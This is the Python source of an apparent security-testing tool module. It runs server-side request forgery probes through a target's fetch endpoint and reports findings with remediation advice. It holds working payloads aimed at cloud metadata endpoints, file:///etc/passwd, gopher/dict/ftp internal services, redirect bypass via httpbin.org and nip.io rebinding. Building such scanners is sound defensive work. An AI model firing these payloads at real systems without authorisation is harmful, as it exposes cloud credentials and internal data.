"""Server-Side Request Forgery (SSRF) testing tools module — KB-aligned edition.

SSRF allows an attacker to coerce a server-side application into sending
crafted requests to unintended destinations. This module covers basic
metadata probing, protocol smuggling, redirect bypass, DNS rebinding, and
blind out-of-band detection.

Enriches findings with references from:
- research/web_security/README.md (OWASP A10:2021 – SSRF)
- research/network_security/README.md (cloud metadata, internal services)
- research/vulnerabilities/README.md (CWE-918)
- research/cloud_security/README.md (AWS/Azure/GCP metadata endpoints)
"""
import logging
import urllib.parse
from typing import Dict, Any, List
from models.session import Finding
from tools.base import BaseTool
from tools.kb_integration import KbEnrichedMixin

logger = logging.getLogger(__name__)


class SsrfTools(BaseTool, KbEnrichedMixin):
    @property
    def tool_name(self) -> str:
        return "ssrf"

    @property
    def description(self) -> str:
        return (
            "Server-Side Request Forgery (SSRF) testing tools (KB-aligned). "
            "Test types: basic, cloud_metadata, protocol_smuggling, redirect_bypass, "
            "dns_rebinding, blind_oob. OWASP A10 / CWE-918."
        )

    async def run_ssrf(self, session_id: str, target: str, test_type: str = "basic", **kwargs) -> Dict[str, Any]:
        """Run SSRF tests."""
        if test_type == "basic":
            return await self._run_basic(session_id, target, **kwargs)
        elif test_type == "cloud_metadata":
            return await self._run_cloud_metadata(session_id, target, **kwargs)
        elif test_type == "protocol_smuggling":
            return await self._run_protocol_smuggling(session_id, target, **kwargs)
        elif test_type == "redirect_bypass":
            return await self._run_redirect_bypass(session_id, target, **kwargs)
        elif test_type == "dns_rebinding":
            return await self._run_dns_rebinding(session_id, target, **kwargs)
        elif test_type == "blind_oob":
            return await self._run_blind_oob(session_id, target, **kwargs)
        else:
            return {"findings": [], "raw": {}, "error": f"Unknown test_type: {test_type}"}

    # ── Basic SSRF (original coverage) ──────────────────────────────────────

    async def _run_basic(self, session_id: str, target: str, **kwargs) -> Dict[str, Any]:
        findings = []
        raw = {}
        fetch_url = kwargs.get("fetch_url", f"{target}/api/fetch")

        payloads = [
            ("aws_metadata", "http://169.254.169.254/latest/meta-data/"),
            ("localhost_ssh", "http://localhost:22"),
            ("localhost_redis", "http://127.0.0.1:6379"),
            ("internal_service", "http://internal-service/admin"),
            ("file_scheme", "file:///etc/passwd"),
        ]

        for test_name, payload_url in payloads:
            cmd = (
                f"curl -s -X POST {fetch_url} "
                f"-H 'Content-Type: application/json' "
                f"-d '{{\"url\":\"{payload_url}\"}}'"
            )
            result = await self._execute(cmd, session_id, timeout=30)
            raw[test_name] = result

            if result.get("returncode") == 0:
                stdout = result.get("stdout", "")
                indicators = {
                    "aws_metadata": ["ami-id", "instance-id", "hostname", "local-ipv4"],
                    "localhost_ssh": ["ssh", "openssh", "protocol"],
                    "localhost_redis": ["+ok", "-err", "redis"],
                    "internal_service": ["<html", "{", "admin", "dashboard"],
                    "file_scheme": ["root:", "bin/", "usr/", "etc/"],
                }
                found_indicators = [ind for ind in indicators.get(test_name, []) if ind in stdout.lower()]
                if found_indicators:
                    f = Finding(
                        session_id=session_id,
                        attack_type="ssrf",
                        confidence=0.9,
                        endpoint=fetch_url,
                        parameter="url",
                        evidence=(
                            f"SSRF confirmed: {test_name} fetched content. "
                            f"Indicators: {', '.join(found_indicators[:3])}. "
                            f"Output: {stdout[:200]}"
                        ),
                        status="confirmed",
                        cvss_score=8.6,
                        severity="high",
                        remediation="Validate and sanitize all URLs; use allowlists; block internal IPs and file:// scheme",
                    )
                    findings.append(self.enrich_finding(f, attack_type="ssrf"))

        if not findings:
            f = Finding(
                session_id=session_id,
                attack_type="ssrf",
                confidence=0.8,
                endpoint=fetch_url,
                evidence="SSRF payloads did not return internal/cloud content",
                status="potential",
                cvss_score=0.0,
                severity="info",
            )
            findings.append(self.enrich_finding(f, attack_type="ssrf"))

        return {"findings": [f.model_dump() for f in findings], "raw": raw}

    # ── Cloud Metadata Probing ───────────────────────────────────────────────

    async def _run_cloud_metadata(self, session_id: str, target: str, **kwargs) -> Dict[str, Any]:
        """Probe AWS, GCP, Azure, and DigitalOcean metadata endpoints via the target proxy."""
        findings = []
        raw = {}
        fetch_url = kwargs.get("fetch_url", f"{target}/api/fetch")

        # (test_name, payload_url, success_indicators)
        cloud_payloads = [
            (
                "aws_imdsv1",
                "http://169.254.169.254/latest/meta-data/",
                ["ami-id", "instance-id", "hostname", "local-ipv4", "iam"],
            ),
            (
                "gcp_metadata",
                "http://metadata.google.internal/computeMetadata/v1/instance/",
                ["instance", "hostname", "zone", "project-id"],
            ),
            (
                "azure_imds",
                "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
                ["compute", "network", "osType"],
            ),
            (
                "digitalocean",
                "http://169.254.169.254/metadata/v1/id",
                ["droplet", "hostname"],
            ),
        ]

        for test_name, payload_url, indicators in cloud_payloads:
            # GCP requires the Metadata-Flavor header; send it via the proxy if supported
            extra_hdr = "-H 'Metadata-Flavor: Google' " if "google" in payload_url else ""
            cmd = (
                f"curl -s -X POST {fetch_url} "
                f"-H 'Content-Type: application/json' "
                f"{extra_hdr}"
                f"-d '{{\"url\":\"{payload_url}\"}}'"
            )
            result = await self._execute(cmd, session_id, timeout=30)
            raw[test_name] = result

            if result.get("returncode") == 0:
                stdout = result.get("stdout", "").lower()
                found = [ind for ind in indicators if ind in stdout]
                if found:
                    f = Finding(
                        session_id=session_id,
                        attack_type="ssrf_cloud_metadata",
                        confidence=0.95,
                        endpoint=fetch_url,
                        parameter="url",
                        evidence=(
                            f"Cloud metadata leaked via {test_name}. "
                            f"Indicators: {', '.join(found[:3])}. Output: {stdout[:200]}"
                        ),
                        status="confirmed",
                        cvss_score=8.6,
                        severity="high",
                        remediation=(
                            "Block access to 169.254.169.254 and metadata DNS names; "
                            "enforce IMDSv2 with session-oriented requests on AWS"
                        ),
                    )
                    findings.append(self.enrich_finding(f, attack_type="ssrf"))

        if not findings:
            f = Finding(
                session_id=session_id,
                attack_type="ssrf_cloud_metadata",
                confidence=0.85,
                endpoint=fetch_url,
                evidence="No cloud metadata responses observed via SSRF payloads",
                status="potential",
                cvss_score=0.0,
                severity="info",
            )
            findings.append(self.enrich_finding(f, attack_type="ssrf"))

        return {"findings": [f.model_dump() for f in findings], "raw": raw}

    # ── Protocol Smuggling ──────────────────────────────────────────────────

    async def _run_protocol_smuggling(self, session_id: str, target: str, **kwargs) -> Dict[str, Any]:
        """Attempt gopher://, file://, dict://, ftp:// payloads through the target fetcher."""
        findings = []
        raw = {}
        fetch_url = kwargs.get("fetch_url", f"{target}/api/fetch")

        payloads = [
            ("file_protocol", "file:///etc/passwd", ["root:", "bin/", "usr/"]),
            ("dict_protocol", "dict://127.0.0.1:11211/stat", ["stat", "version", "uptime"]),
            ("ftp_protocol", "ftp://anonymous:anonymous@127.0.0.1/", ["220", "230", "ftp"]),
            ("gopher_protocol", "gopher://127.0.0.1:9000/_test", ["gopher", "test"]),
        ]

        for test_name, payload_url, indicators in payloads:
            cmd = (
                f"curl -s -X POST {fetch_url} "
                f"-H 'Content-Type: application/json' "
                f"-d '{{\"url\":\"{payload_url}\"}}'"
            )
            result = await self._execute(cmd, session_id, timeout=30)
            raw[test_name] = result

            if result.get("returncode") == 0:
                stdout = result.get("stdout", "").lower()
                found = [ind for ind in indicators if ind in stdout]
                if found:
                    f = Finding(
                        session_id=session_id,
                        attack_type="ssrf_protocol_smuggling",
                        confidence=0.9,
                        endpoint=fetch_url,
                        parameter="url",
                        evidence=(
                            f"Protocol smuggling confirmed: {test_name} responded. "
                            f"Indicators: {', '.join(found[:3])}. Output: {stdout[:200]}"
                        ),
                        status="confirmed",
                        cvss_score=8.6,
                        severity="high",
                        remediation="Reject non-HTTP(S) URL schemes; use strict parser allowlists",
                    )
                    findings.append(self.enrich_finding(f, attack_type="ssrf"))

        if not findings:
            f = Finding(
                session_id=session_id,
                attack_type="ssrf_protocol_smuggling",
                confidence=0.8,
                endpoint=fetch_url,
                evidence="Non-HTTP(S) schemes were rejected or produced no meaningful response",
                status="potential",
                cvss_score=0.0,
                severity="info",
            )
            findings.append(self.enrich_finding(f, attack_type="ssrf"))

        return {"findings": [f.model_dump() for f in findings], "raw": raw}

    # ── Redirect Bypass ─────────────────────────────────────────────────────

    async def _run_redirect_bypass(self, session_id: str, target: str, **kwargs) -> Dict[str, Any]:
        """Use an external redirector to bypass naive URL allowlists.

        Deviation note: we rely on httpbin.org as a known redirector. If outbound
        access to httpbin is unavailable the test degrades gracefully to an info
        finding describing the technique.
        """
        findings = []
        raw = {}
        fetch_url = kwargs.get("fetch_url", f"{target}/api/fetch")
        redirector = kwargs.get("redirector", "https://httpbin.org/redirect-to")
        inner = urllib.parse.quote("http://169.254.169.254/latest/meta-data/", safe="")
        payload_url = f"{redirector}?url={inner}"

        cmd = (
            f"curl -s -X POST {fetch_url} "
            f"-H 'Content-Type: application/json' "
            f"-d '{{\"url\":\"{payload_url}\"}}'"
        )
        result = await self._execute(cmd, session_id, timeout=45)
        raw["redirect_bypass"] = result

        if result.get("returncode") == 0:
            stdout = result.get("stdout", "").lower()
            indicators = ["ami-id", "instance-id", "hostname", "local-ipv4"]
            found = [ind for ind in indicators if ind in stdout]
            if found:
                f = Finding(
                    session_id=session_id,
                    attack_type="ssrf_redirect_bypass",
                    confidence=0.9,
                    endpoint=fetch_url,
                    parameter="url",
                    evidence=(
                        f"Redirect bypass confirmed: target followed redirect to internal metadata. "
                        f"Indicators: {', '.join(found[:3])}. Output: {stdout[:200]}"
                    ),
                    status="confirmed",
                    cvss_score=8.6,
                    severity="high",
                    remediation="Validate final resolved URL after following redirects; block internal IPs post-redirect",
                )
                findings.append(self.enrich_finding(f, attack_type="ssrf"))
            else:
                # No metadata returned — could mean no vulnerability or redirector down
                f = Finding(
                    session_id=session_id,
                    attack_type="ssrf_redirect_bypass",
                    confidence=0.6,
                    endpoint=fetch_url,
                    evidence=(
                        f"Redirect bypass test completed but no metadata observed. "
                        f"Payload: {payload_url}"
                    ),
                    status="potential",
                    cvss_score=0.0,
                    severity="info",
                    remediation="Validate final resolved URL after following redirects; block internal IPs post-redirect",
                )
                findings.append(self.enrich_finding(f, attack_type="ssrf"))
        else:
            f = Finding(
                session_id=session_id,
                attack_type="ssrf_redirect_bypass",
                confidence=0.5,
                endpoint=fetch_url,
                evidence="Redirect bypass test inconclusive (request failed or blocked)",
                status="potential",
                cvss_score=0.0,
                severity="info",
            )
            findings.append(self.enrich_finding(f, attack_type="ssrf"))

        return {"findings": [f.model_dump() for f in findings], "raw": raw}

    # ── DNS Rebinding ───────────────────────────────────────────────────────

    async def _run_dns_rebinding(self, session_id: str, target: str, **kwargs) -> Dict[str, Any]:
        """Use wildcard DNS (nip.io) to bypass IP-based allowlists.

        If the target resolves hostnames and does not re-check the resolved IP
        after DNS lookup, a request to 7f000001.nip.io will reach 127.0.0.1.
        """
        findings = []
        raw = {}
        fetch_url = kwargs.get("fetch_url", f"{target}/api/fetch")

        # nip.io resolves anything.x.y.z.nip.io to x.y.z
        rebinding_payloads = [
            ("localhost_nip", "http://7f000001.nip.io/", ["<!doctype", "<html", "directory", "index"]),
            ("metadata_nip", "http://169-254-169-254.nip.io/latest/meta-data/", ["ami-id", "instance-id"]),
        ]

        for test_name, payload_url, indicators in rebinding_payloads:
            cmd = (
                f"curl -s -X POST {fetch_url} "
                f"-H 'Content-Type: application/json' "
                f"-d '{{\"url\":\"{payload_url}\"}}'"
            )
            result = await self._execute(cmd, session_id, timeout=30)
            raw[test_name] = result

            if result.get("returncode") == 0:
                stdout = result.get("stdout", "").lower()
                found = [ind for ind in indicators if ind in stdout]
                if found:
                    f = Finding(
                        session_id=session_id,
                        attack_type="ssrf_dns_rebinding",
                        confidence=0.9,
                        endpoint=fetch_url,
                        parameter="url",
                        evidence=(
                            f"DNS rebinding confirmed: {test_name} resolved internal IP via nip.io. "
                            f"Indicators: {', '.join(found[:3])}. Output: {stdout[:200]}"
                        ),
                        status="confirmed",
                        cvss_score=8.6,
                        severity="high",
                        remediation="Resolve DNS before allowlist check and validate the resolved IP; do not rely on hostname-only filters",
                    )
                    findings.append(self.enrich_finding(f, attack_type="ssrf"))

        if not findings:
            f = Finding(
                session_id=session_id,
                attack_type="ssrf_dns_rebinding",
                confidence=0.8,
                endpoint=fetch_url,
                evidence="DNS rebinding payloads (nip.io) did not return internal content",
                status="potential",
                cvss_score=0.0,
                severity="info",
            )
            findings.append(self.enrich_finding(f, attack_type="ssrf"))

        return {"findings": [f.model_dump() for f in findings], "raw": raw}

    # ── Blind / Out-of-Band ────────────────────────────────────────────────

    async def _run_blind_oob(self, session_id: str, target: str, **kwargs) -> Dict[str, Any]:
        """Stub for blind SSRF / out-of-band detection.

        TODO: This test requires an external OOB collaborator infrastructure
        (e.g., Burp Collaborator, Interactsh, or a custom DNS/HTTP callback
        server) to confirm that the target made a request to an attacker-
        controlled endpoint. Once OOB infra is integrated, this method should:

        1. Generate a unique callback URL (e.g., https://<uuid>.oob.example/)
        2. Submit it to the target via the SSRF vector
        3. Poll the callback server for an incoming request
        4. Report a confirmed blind SSRF finding if the callback fires

        Until then, this stub produces an informational finding documenting
        the gap and the required infrastructure.
        """
        findings = []
        raw = {}
        fetch_url = kwargs.get("fetch_url", f"{target}/api/fetch")

        f = Finding(
            session_id=session_id,
            attack_type="ssrf_blind_oob",
            confidence=1.0,
            endpoint=fetch_url,
            parameter="url",
            evidence=(
                "Blind SSRF detection is not yet active. "
                "An OOB callback infrastructure (Interactsh, Burp Collaborator, or custom DNS) "
                "is required to confirm that the target performs backend requests to attacker-controlled URLs."
            ),
            status="potential",
            cvss_score=0.0,
            severity="info",
            remediation=(
                "Integrate an OOB callback service, then re-run this test with a unique "
                "callback URL submitted through the suspected SSRF vector."
            ),
        )
        findings.append(self.enrich_finding(f, attack_type="ssrf"))
        raw["oob_stub"] = {"note": "OOB infrastructure not configured", "status": "skipped"}

        return {"findings": [f.model_dump() for f in findings], "raw": raw}
